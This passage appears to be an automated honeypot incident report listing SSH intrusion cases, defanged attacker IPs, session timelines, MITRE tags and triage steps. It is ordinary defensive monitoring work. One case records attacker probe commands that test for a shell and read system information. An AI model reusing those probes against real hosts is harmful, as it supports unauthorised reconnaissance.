| **Last Seen** | 2026-12-27 04:39 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo SHELL_TEST, /bin/busybox TEST, cat /proc, ./` |
| **TTPs (MITRE)** | T1078 · T1083 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 04:39:12` | `cowrie.session.connect` |
| `2026-12-27 04:39:13` | `cowrie.login.success` |
| `2026-12-27 04:39:13` | `cowrie.session.params` |
| `2026-12-27 04:39:14` | `cowrie.command.input` |
| `2026-12-27 04:39:14` | `cowrie.command.input` |
| `2026-12-27 04:39:15` | `cowrie.command.input` |
| `2026-12-27 04:39:16` | `cowrie.command.input` |
| `2026-12-27 04:39:16` | `cowrie.command.failed` |
| `2026-12-27 04:39:16` | `cowrie.log.closed` |
| `2026-12-27 04:39:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]14` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]14` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1db84e7efcee

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-27 04:41 |
| **Last Seen** | 2026-12-27 04:41 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 04:41:53` | `cowrie.session.connect` |
| `2026-12-27 04:41:53` | `cowrie.client.version` |
| `2026-12-27 04:41:53` | `cowrie.client.kex` |
| `2026-12-27 04:41:53` | `cowrie.login.success` |
| `2026-12-27 04:41:54` | `cowrie.direct-tcpip.request` |
| `2026-12-27 04:41:54` | `cowrie.direct-tcpip.ja4` |
| `2026-12-27 04:41:54` | `cowrie.direct-tcpip.data` |
| `2026-12-27 04:41:54` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (272) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-8184e48d98de | HIGH | `138.226.239[.]234` | 2026-12-27 04:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-aacfc2933cdb | HIGH | `77.90.185[.]29` | 2026-12-27 04:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c3dce1293424 | HIGH | `8.219.245[.]100` | 2026-12-27 04:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a53fd9ddfbfb | HIGH | `103.61.71[.]30` | 2026-12-27 04:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b7fd25b8fb46 | HIGH | `122.176.122[.]24` | 2026-12-27 04:53 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2fba58a5dffb | HIGH | `47.251.185[.]228` | 2026-12-27 04:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b07f12548d8b | HIGH | `47.76.194[.]102` | 2026-12-27 04:57 | Y | 0 | 0 | `T1078 · T1592` |
| IR-18889de4eb4c | HIGH | `77.179.111[.]204` | 2026-12-27 04:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-13d082ae42a5 | HIGH | `43.163.195[.]193` | 2026-12-27 04:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-db63364bc09d | HIGH | `118.145.136[.]183` | 2026-12-27 04:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-573f14f3deae | HIGH | `64.227.176[.]54` | 2026-12-27 04:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-513243169ea5 | HIGH | `178.128.6[.]196` | 2026-12-27 05:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0affc7863d2b | HIGH | `47.237.150[.]54` | 2026-12-27 05:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fd6cab2f312d | HIGH | `47.237.120[.]70` | 2026-12-27 05:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-797ad571afcd | HIGH | `185.76.15[.]24` | 2026-12-27 05:04 | Y | 30 | 0 | `T1003.008 · T1078 · T1083` |
| IR-e593b5a9a0e1 | HIGH | `62.169.26[.]194` | 2026-12-27 05:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ce751bf0a7b4 | HIGH | `103.20.223[.]33` | 2026-12-27 05:05 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c7f7f9576bfe | HIGH | `47.236.173[.]112` | 2026-12-27 05:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5261aabdefbc | HIGH | `14.103.118[.]177` | 2026-12-27 05:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-982be7804e67 | HIGH | `103.214.55[.]7` | 2026-12-27 05:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a5ba77ad1d67 | HIGH | `8.222.158[.]243` | 2026-12-27 05:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-546733ce53e1 | HIGH | `93.63.237[.]36` | 2026-12-27 05:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5c4b1768f4c8 | HIGH | `8.209.241[.]27` | 2026-12-27 05:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-70895e20b0f5 | HIGH | `121.40.225[.]2` | 2026-12-27 05:36 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6d4e699fd370 | HIGH | `121.40.56[.]225` | 2026-12-27 05:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-06ad7e4d153f | HIGH | `47.238.77[.]84` | 2026-12-27 05:37 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-198a3f5d7986 | HIGH | `47.238.77[.]84` | 2026-12-27 05:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c9d7bc5b0846 | HIGH | `210.114.17[.]117` | 2026-12-27 05:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cb2362540455 | HIGH | `94.82.173[.]194` | 2026-12-27 05:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b3e884112c0b | HIGH | `14.103.118[.]177` | 2026-12-27 05:48 | Y | 13 | 0 | `T1003.008 · T1078 · T1083` |
| IR-fc67db6f13fb | HIGH | `80.94.92[.]69` | 2026-12-27 05:57 | Y | 4 | 0 | `T1078 · T1083` |
| IR-b8274b8e3b6c | HIGH | `35.206.147[.]18` | 2026-12-27 06:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6cfc2021ad8b | HIGH | `80.94.92[.]55` | 2026-12-27 06:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7cce3c8ad7c7 | HIGH | `80.94.92[.]234` | 2026-12-27 06:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7799d35ed364 | HIGH | `49.233.30[.]106` | 2026-12-27 06:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a55cd4f1e227 | HIGH | `80.94.92[.]55` | 2026-12-27 06:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-48e898f5cecd | HIGH | `80.94.92[.]234` | 2026-12-27 06:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e617f72a08f5 | HIGH | `80.94.92[.]55` | 2026-12-27 06:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0a14535a7103 | HIGH | `80.94.92[.]55` | 2026-12-27 06:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-172405c2060d | HIGH | `80.94.92[.]55` | 2026-12-27 06:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a6c2890a442b | HIGH | `80.94.92[.]55` | 2026-12-27 06:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ab2e6ae3d918 | HIGH | `119.91.238[.]207` | 2026-12-27 06:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-016fc2949d19 | HIGH | `80.94.92[.]55` | 2026-12-27 06:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ec13fea64ad2 | HIGH | `80.94.92[.]55` | 2026-12-27 06:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7ca88f53c74f | HIGH | `80.94.92[.]55` | 2026-12-27 06:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-86b97e7d602b | HIGH | `80.94.92[.]10` | 2026-12-27 06:32 | Y | 0 | 0 | `T1078` |
| IR-99402b7284e1 | HIGH | `80.94.92[.]55` | 2026-12-27 06:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-723cef47ce69 | HIGH | `80.94.92[.]55` | 2026-12-27 06:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bd3ddf7b8b12 | HIGH | `80.94.92[.]55` | 2026-12-27 06:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ae5bd701caee | HIGH | `47.236.238[.]5` | 2026-12-27 06:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8deee795a867 | HIGH | `80.94.92[.]55` | 2026-12-27 06:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-99c83e85849a | HIGH | `80.94.92[.]55` | 2026-12-27 06:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-671aee778478 | HIGH | `80.94.92[.]55` | 2026-12-27 06:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-57858bd5b5c2 | HIGH | `80.94.92[.]55` | 2026-12-27 06:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2843d256209d | HIGH | `138.226.239[.]234` | 2026-12-27 06:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-da5f0e4c2741 | HIGH | `77.90.185[.]29` | 2026-12-27 06:56 | Y | 0 | 0 | `T1078 · T1592` |
| IR-068d34cbf89b | HIGH | `194.31.141[.]6` | 2026-12-27 06:58 | Y | 0 | 0 | `T1078` |
| IR-3ec47e80d850 | HIGH | `138.226.239[.]233` | 2026-12-27 07:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-439f841c0eb4 | HIGH | `8.137.172[.]207` | 2026-12-27 07:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a12b74c66b9a | HIGH | `47.79.151[.]147` | 2026-12-27 07:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-585db024712e | HIGH | `161.97.125[.]95` | 2026-12-27 07:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fc97bc6e844b | HIGH | `172.104.11[.]4` | 2026-12-27 08:04 | Y | 3 | 0 | `T1078` |
| IR-c546111341ab | HIGH | `36.66.16[.]233` | 2026-12-27 08:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-78537377e08f | HIGH | `31.70.91[.]81` | 2026-12-27 08:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-efc862fe438f | HIGH | `103.211.219[.]58` | 2026-12-27 08:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-72461808d773 | HIGH | `178.128.111[.]98` | 2026-12-27 08:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d493bf6b307c | HIGH | `111.229.122[.]65` | 2026-12-27 08:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9b34709281f2 | HIGH | `47.237.179[.]138` | 2026-12-27 08:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ae4d7df5ec90 | HIGH | `49.233.30[.]106` | 2026-12-27 08:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-93b80401b2c5 | HIGH | `121.41.170[.]181` | 2026-12-27 08:36 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e64ab0d6cab1 | HIGH | `8.217.107[.]166` | 2026-12-27 08:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d7f15acd7663 | HIGH | `113.137.40[.]250` | 2026-12-27 08:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8c4e96fb753f | HIGH | `196.251.102[.]210` | 2026-12-27 08:55 | Y | 1 | 1 | `T1078 · T1105 · T1592` |
| IR-e324655ae4f4 | HIGH | `47.236.149[.]23` | 2026-12-27 08:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-28bf02806a18 | HIGH | `185.224.3[.]76` | 2026-12-27 08:56 | Y | 0 | 0 | `T1078` |
| IR-2a1f764fff55 | HIGH | `138.226.239[.]233` | 2026-12-27 09:13 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7ec49e48d4c1 | HIGH | `77.90.185[.]29` | 2026-12-27 09:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a036b3ed659d | HIGH | `121.147.201[.]82` | 2026-12-27 09:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-059bf6663507 | HIGH | `115.243.248[.]82` | 2026-12-27 09:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0633388e0bd4 | HIGH | `209.38.231[.]113` | 2026-12-27 09:34 | Y | 0 | 0 | `T1078` |
| IR-3849ac73e3bf | HIGH | `82.67.203[.]189` | 2026-12-27 09:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a39618f79a60 | HIGH | `209.38.231[.]113` | 2026-12-27 09:36 | Y | 8 | 0 | `T1078` |
| IR-9ad7bbd6e55a | HIGH | `167.172.102[.]237` | 2026-12-27 09:36 | Y | 2 | 0 | `T1078` |
| IR-e3244b081781 | HIGH | `165.227.142[.]176` | 2026-12-27 09:36 | Y | 3 | 0 | `T1078` |
| IR-0030f0769dc8 | HIGH | `165.227.140[.]47` | 2026-12-27 09:36 | Y | 2 | 0 | `T1078` |
| IR-edd69d448768 | HIGH | `164.92.241[.]119` | 2026-12-27 09:36 | Y | 2 | 0 | `T1078` |
| IR-d82e05855cb1 | HIGH | `98.17.200[.]45` | 2026-12-27 09:42 | Y | 2 | 0 | `T1078 · T1110.001 · T1592` |
| IR-e99e346f242f | HIGH | `92.118.39[.]71` | 2026-12-27 09:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1c4feaa62ce6 | HIGH | `92.118.39[.]71` | 2026-12-27 09:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cbc4845743e0 | HIGH | `92.118.39[.]71` | 2026-12-27 09:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d78999aa5ec1 | HIGH | `92.118.39[.]71` | 2026-12-27 09:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5c4cd8508820 | HIGH | `92.118.39[.]71` | 2026-12-27 09:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9cc1faf71cb1 | HIGH | `92.118.39[.]71` | 2026-12-27 09:54 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d7ddfa672c2a | HIGH | `92.118.39[.]71` | 2026-12-27 09:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-32f5d6619a06 | HIGH | `92.118.39[.]71` | 2026-12-27 09:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1ec4e0c800e7 | HIGH | `92.118.39[.]71` | 2026-12-27 10:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-744903f49e06 | HIGH | `92.118.39[.]71` | 2026-12-27 10:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9da68497839a | HIGH | `92.118.39[.]71` | 2026-12-27 10:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7f8a94e3fb69 | HIGH | `92.118.39[.]71` | 2026-12-27 10:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-842cdad114bd | HIGH | `170.106.64[.]85` | 2026-12-27 10:06 | Y | 0 | 0 | `T1078 · T1592` |
_… 172 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `139.19.117[.]129` | **7** | 2026-12-27 03:28 | 2026-12-27 14:19 | 1m | 11 | `T1110.001 · T1592` | 🟢 LOW |
| `186.195.16[.]41` | **3** | 2026-12-27 09:08 | 2026-12-27 12:09 | 4m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | **2** | 2026-12-27 04:25 | 2026-12-27 06:24 | 0m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]234` | **2** | 2026-12-27 13:55 | 2026-12-27 15:46 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `80.94.92[.]55` | **2** | 2026-12-27 05:58 | 2026-12-27 06:25 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `92.118.39[.]14` | **2** | 2026-12-27 03:08 | 2026-12-27 04:39 | 0m | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]71` | **2** | 2026-12-27 09:51 | 2026-12-27 10:10 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `103.151.46[.]113` | 1 | 2026-12-27 08:58 | 2026-12-27 08:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.244.89[.]217` | 1 | 2026-12-27 14:16 | 2026-12-27 14:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `107.178.7[.]126` | 1 | 2026-12-27 04:32 | 2026-12-27 04:32 | 30s | 0 | `T1592` | 🟢 LOW |
| `111.229.21[.]204` | 1 | 2026-12-27 16:22 | 2026-12-27 16:24 | 120s | 0 | `T1592` | 🟢 LOW |
| `114.30.86[.]98` | 1 | 2026-12-27 12:25 | 2026-12-27 12:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `116.59.29[.]39` | 1 | 2026-12-27 16:26 | 2026-12-27 16:26 | 13s | 0 | `T1592` | 🟢 LOW |
| `125.67.66[.]240` | 1 | 2026-12-27 06:29 | 2026-12-27 06:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `13.143.244[.]53` | 1 | 2026-12-27 16:07 | 2026-12-27 16:09 | 120s | 0 | `T1592` | 🟢 LOW |
| `131.221.66[.]73` | 1 | 2026-12-27 10:31 | 2026-12-27 10:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `14.103.118[.]177` | 1 | 2026-12-27 05:50 | 2026-12-27 05:50 | 11s | 0 | `T1592` | 🟢 LOW |
| `14.116.221[.]123` | 1 | 2026-12-27 12:57 | 2026-12-27 12:57 | 1s | 0 | `T1592` | 🟢 LOW |
| `141.98.11[.]118` | 1 | 2026-12-27 09:44 | 2026-12-27 09:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `141.98.11[.]236` | 1 | 2026-12-27 04:15 | 2026-12-27 04:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `147.30.232[.]122` | 1 | 2026-12-27 04:34 | 2026-12-27 04:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `152.89.168[.]220` | 1 | 2026-12-27 05:00 | 2026-12-27 05:00 | 30s | 0 | `T1592` | 🟢 LOW |
| `160.251.16[.]11` | 1 | 2026-12-27 13:49 | 2026-12-27 13:49 | 1s | 0 | `T1592` | 🟢 LOW |
| `164.92.183[.]179` | 1 | 2026-12-27 09:36 | 2026-12-27 09:36 | 2s | 0 | `T1592` | 🟢 LOW |
| `164.92.241[.]119` | 1 | 2026-12-27 09:36 | 2026-12-27 09:36 | 2s | 0 | `T1592` | 🟢 LOW |
| `165.227.142[.]176` | 1 | 2026-12-27 09:36 | 2026-12-27 09:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.104.11[.]4` | 1 | 2026-12-27 08:04 | 2026-12-27 08:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.235.41[.]44` | 1 | 2026-12-27 05:15 | 2026-12-27 05:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `178.141.137[.]42` | 1 | 2026-12-27 15:12 | 2026-12-27 15:12 | 14s | 0 | `T1592` | 🟢 LOW |
| `179.162.187[.]150` | 1 | 2026-12-27 06:22 | 2026-12-27 06:22 | 12s | 0 | `T1592` | 🟢 LOW |
| `180.184.141[.]117` | 1 | 2026-12-27 16:11 | 2026-12-27 16:13 | 120s | 0 | `T1592` | 🟢 LOW |
| `181.46.193[.]93` | 1 | 2026-12-27 04:37 | 2026-12-27 04:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `182.43.83[.]247` | 1 | 2026-12-27 12:10 | 2026-12-27 12:12 | 120s | 0 | `T1592` | 🟢 LOW |
| `185.242.3[.]144` | 1 | 2026-12-27 04:45 | 2026-12-27 04:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.30.203[.]21` | 1 | 2026-12-27 03:50 | 2026-12-27 03:50 | 13s | 0 | `T1592` | 🟢 LOW |
| `185.84.188[.]237` | 1 | 2026-12-27 13:52 | 2026-12-27 13:53 | 14s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-27 03:23 | 2026-12-27 03:25 | 120s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-27 06:19 | 2026-12-27 06:21 | 93s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-27 14:29 | 2026-12-27 14:31 | 120s | 0 | `T1592` | 🟢 LOW |
| `195.170.172[.]215` | 1 | 2026-12-27 05:54 | 2026-12-27 05:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.189.208[.]78` | 1 | 2026-12-27 03:39 | 2026-12-27 03:39 | 13s | 0 | `T1592` | 🟢 LOW |
| `195.96.139[.]222` | 1 | 2026-12-27 15:30 | 2026-12-27 15:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.83.27[.]50` | 1 | 2026-12-27 12:17 | 2026-12-27 12:17 | 10s | 0 | `T1592` | 🟢 LOW |
| `201.17.221[.]85` | 1 | 2026-12-27 12:46 | 2026-12-27 12:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `201.79.1[.]172` | 1 | 2026-12-27 09:36 | 2026-12-27 09:36 | 20s | 0 | `T1592` | 🟢 LOW |
| `209.38.231[.]113` | 1 | 2026-12-27 09:34 | 2026-12-27 09:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]80` | 1 | 2026-12-27 16:28 | 2026-12-27 16:29 | 10s | 0 | `T1592` | 🟢 LOW |
| `221.228.10[.]71` | 1 | 2026-12-27 14:01 | 2026-12-27 14:01 | 3s | 0 | `T1592` | 🟢 LOW |
| `23.92.1[.]149` | 1 | 2026-12-27 15:21 | 2026-12-27 15:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `27.112.70[.]187` | 1 | 2026-12-27 10:32 | 2026-12-27 10:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.147[.]18` | 1 | 2026-12-27 06:02 | 2026-12-27 06:02 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.107[.]20` | 1 | 2026-12-27 06:03 | 2026-12-27 06:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.113[.]154` | 1 | 2026-12-27 03:50 | 2026-12-27 03:50 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.65[.]152` | 1 | 2026-12-27 03:06 | 2026-12-27 03:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.70[.]211` | 1 | 2026-12-27 04:37 | 2026-12-27 04:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `36.133.188[.]90` | 1 | 2026-12-27 05:52 | 2026-12-27 05:54 | 120s | 0 | `T1592` | 🟢 LOW |
| `36.213.140[.]70` | 1 | 2026-12-27 04:33 | 2026-12-27 04:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `40.124.123[.]200` | 1 | 2026-12-27 16:17 | 2026-12-27 16:17 | 10s | 0 | `T1592` | 🟢 LOW |
| `42.51.32[.]228` | 1 | 2026-12-27 03:18 | 2026-12-27 03:20 | 120s | 0 | `T1592` | 🟢 LOW |
| `45.33.87[.]75` | 1 | 2026-12-27 04:18 | 2026-12-27 04:19 | 32s | 0 | `T1592` | 🟢 LOW |
| `45.56.104[.]206` | 1 | 2026-12-27 08:17 | 2026-12-27 08:18 | 31s | 0 | `T1592` | 🟢 LOW |
| `47.58.71[.]61` | 1 | 2026-12-27 14:18 | 2026-12-27 14:18 | 12s | 0 | `T1592` | 🟢 LOW |
| `49.51.182[.]144` | 1 | 2026-12-27 03:59 | 2026-12-27 03:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `50.116.58[.]244` | 1 | 2026-12-27 06:18 | 2026-12-27 06:19 | 32s | 0 | `T1592` | 🟢 LOW |
| `52.165.89[.]155` | 1 | 2026-12-27 10:27 | 2026-12-27 10:28 | 9s | 0 | `T1592` | 🟢 LOW |
| `54.174.83[.]145` | 1 | 2026-12-27 14:37 | 2026-12-27 14:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `62.16.15[.]68` | 1 | 2026-12-27 15:03 | 2026-12-27 15:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.23.186[.]166` | 1 | 2026-12-27 05:26 | 2026-12-27 05:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]122` | 1 | 2026-12-27 04:41 | 2026-12-27 04:41 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]167` | 1 | 2026-12-27 07:48 | 2026-12-27 07:48 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]186` | 1 | 2026-12-27 05:09 | 2026-12-27 05:09 | 4s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]142` | 1 | 2026-12-27 09:38 | 2026-12-27 09:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `65.49.20[.]69` | 1 | 2026-12-27 09:37 | 2026-12-27 09:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]166` | 1 | 2026-12-27 04:47 | 2026-12-27 04:47 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]71` | 1 | 2026-12-27 05:18 | 2026-12-27 05:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]136` | 1 | 2026-12-27 04:45 | 2026-12-27 04:46 | 3s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]139` | 1 | 2026-12-27 05:49 | 2026-12-27 05:49 | 4s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]191` | 1 | 2026-12-27 16:48 | 2026-12-27 16:48 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]99` | 1 | 2026-12-27 12:53 | 2026-12-27 12:53 | 1s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]178` | 1 | 2026-12-27 16:48 | 2026-12-27 16:49 | 20s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]195` | 1 | 2026-12-27 03:52 | 2026-12-27 03:52 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]200` | 1 | 2026-12-27 16:49 | 2026-12-27 16:50 | 11s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]48` | 1 | 2026-12-27 13:24 | 2026-12-27 13:24 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]60` | 1 | 2026-12-27 04:49 | 2026-12-27 04:49 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]96` | 1 | 2026-12-27 04:46 | 2026-12-27 04:46 | 31s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]227` | 1 | 2026-12-27 03:50 | 2026-12-27 03:51 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]246` | 1 | 2026-12-27 03:51 | 2026-12-27 03:52 | 14s | 0 | `T1592` | 🟢 LOW |
| `68.46.176[.]204` | 1 | 2026-12-27 08:05 | 2026-12-27 08:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-27 12:32 | 2026-12-27 12:33 | 65s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-27 10:22 | 2026-12-27 10:22 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]168` | 1 | 2026-12-27 14:18 | 2026-12-27 14:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-27 07:12 | 2026-12-27 07:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-27 16:21 | 2026-12-27 16:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `8.211.32[.]121` | 1 | 2026-12-27 10:49 | 2026-12-27 10:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]234` | 1 | 2026-12-27 06:02 | 2026-12-27 06:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]69` | 1 | 2026-12-27 05:57 | 2026-12-27 05:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]69` | 1 | 2026-12-27 12:43 | 2026-12-27 12:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.122.129[.]104` | 1 | 2026-12-27 14:42 | 2026-12-27 14:42 | 30s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-27 09:09 | 2026-12-27 09:09 | 10s | 0 | `T1592` | 🟢 LOW |
